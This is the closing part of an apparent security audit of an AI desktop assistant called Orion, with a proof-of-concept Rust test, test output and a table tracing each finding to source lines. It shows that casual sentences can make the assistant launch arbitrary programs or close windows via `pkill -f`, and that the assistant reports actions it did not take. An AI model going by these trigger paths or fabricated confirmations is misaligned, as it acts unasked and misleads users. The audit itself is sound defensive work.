    async fn poc_8_a_pure_question_is_hijacked_into_a_desktop_action() {
        let mgr = OsAutomationManager::new();
        let question = "explain how a calculator works";
        let res = detect_and_execute_desktop_action(question, &mgr).await
            .expect("the detector must capture this question");
        assert_eq!(res.action_type, "calculator");
        assert!(res.direct_answer.contains("Calculator"), "direct answer is the hardcoded string");
        println!("TEST 8 hijacked answer for {:?}: {}", question, res.direct_answer);
    }
}
```

**What came back**

```
running 6 tests
test automation::poc_tests::poc_1_launch_app_runs_an_arbitrary_program ... ok
test automation::poc_tests::poc_2_autonomous_hook_launches_arbitrary_program_from_a_sentence ... ok
test automation::poc_tests::poc_3_detector_fires_on_conversational_mentions ... ok
test automation::poc_tests::poc_4_the_only_guard_is_a_length_cap ... ok
test automation::poc_tests::poc_5_unknown_element_ref_falls_back_to_a_fixed_coordinate ... ok
test automation::poc_tests::poc_6_close_window_uses_a_full_command_line_pattern_kill ... ok

TEST 3 fired on: ["explain how a calculator works", "the calc function in my code is wrong",
                 "show me the documents", "open the file manager", "write down the meeting notes",
                 "open downloads"]
TEST 3 mismatches: []

running 2 tests
TEST 7 wrong: ["10 + 5 * 2: expected 20, got 10 (reported as '5 * 2 = 10')",
               "2 * 3 + 4: expected 10, got 6 (reported as '2 * 3 = 6')",
               "100 - 20 - 5: expected 75, got 80 (reported as '100 - 20 = 80')"]
test automation::poc_tests2::poc_7_math_evaluator_ignores_operator_precedence ... ok
test automation::poc_tests2::poc_8_a_pure_question_is_hijacked_into_a_desktop_action ... ok

TEST 8 hijacked answer for "explain how a calculator works":
    I have opened **Calculator** on your screen ready for your calculations.

test result: ok. 8 passed; 0 failed
```

---

## Appendix B — where each claim comes from

Every claim above traces to a line of Orion's code or to a test above.

| Claim | Where |
|---|---|
| The permission system's `evaluate` is never called | `grep -rn "\.evaluate(\|broker\." src-tauri/src/ --include=*.rs` outside `broker/` — 5 hits, all read-only or admin |
| Confirming a ticket runs nothing | `src-tauri/src/lib.rs:2707-2712` — returns `action.target_summary()` |
| `desktop_execute_plan` is unguarded | Scan of every `async fn desktop_*` body for `require_action_opt_in`; only this one lacks it |
| `browser_snapshot` is unguarded and makes a request | `lib.rs:1819` → `browser/mod.rs:78` → `driver.rs:141` → `driver.rs:110` |
| "Focus window" and "close window" have no permission level | All 22 `ActionKind` variants in `broker/tier.rs:64-122` — only 5 are desktop |
| The detector fires on bare nouns | `automation/mod.rs:291-302` — branch 1 needs no verb |
| Only a 35-character cap guards the launcher | `automation/mod.rs:436-443` |
| Linux runs arbitrary programs | `automation/driver.rs:143-152` — **tests 1, 2, 4** |
| Linux closes by text match | `automation/driver.rs:224-226` — `pkill -f` — **test 6** |
| Mac/Linux use `xdotool` | `automation/driver.rs` — 188, 224, 262, 305, 355 |
| `xdotool` isn't a dependency | `grep -rn "xdotool" scripts/ docs/` — zero hits; `which xdotool` → not installed |
| Errors from those calls are discarded | `let _ = Command::new("xdotool")….output();` at all five sites |
| Window positions are made up | `automation/driver.rs:411` — `rect: [100 + (idx as i32 * 30), …]` |
| Mac/Linux snapshot is a hardcoded literal | `automation/driver.rs:502-590` |
| Active window is guessed from list order | `automation/driver.rs:409` — `is_active: idx == 0` |
| Unknown button clicks `[200, 200]` | `automation/mod.rs:86` — **test 5** |
| No confidence in the transcript | `voice/transcribe.rs:62-68` — `Transcript { text, elapsed_ms }` |
| The browser's confidence is thrown away | `src/VoiceButton.jsx:178-181` — only `transcript` is read |
| Voice and typing meet at one place | `src/App.jsx:1347` (`sendMessage`), `src/App.jsx:1494` (`onTranscript` → `sendMessage(clean, true)`) |
| The voice flag only affects speech-out | `src/App.jsx:1356` (`lastSourceRef`), `src/App.jsx:1215` (only read) |
| Noise detection is the trigger | `voice/listener.rs:146-157` — `Waiting` + speech → `BeginCapture` |
| The browser feature launches nothing | `grep -rn "Command::new\|spawn(" src-tauri/src/browser/` — one `which` probe at `driver.rs:50` |
| No domain allowlist in the browser | `grep -rni "allowlist\|allowed_domain" src-tauri/src/browser/` — zero hits |
| The gate list is hand-written and drifted | `scripts/test-suite.mjs:859-875` — `desktop_execute_plan` missing |
| Only pure functions are tested | `grep -c "#\[test\]\|#\[tokio::test\]" src-tauri/src/automation/*.rs` → `ax.rs` 1, `driver.rs` **0**, `mod.rs` 7 |

---

*No production code was changed to produce this document. The tree matches `45b6ce8`
apart from the documentation corrections listed in the commit message.*
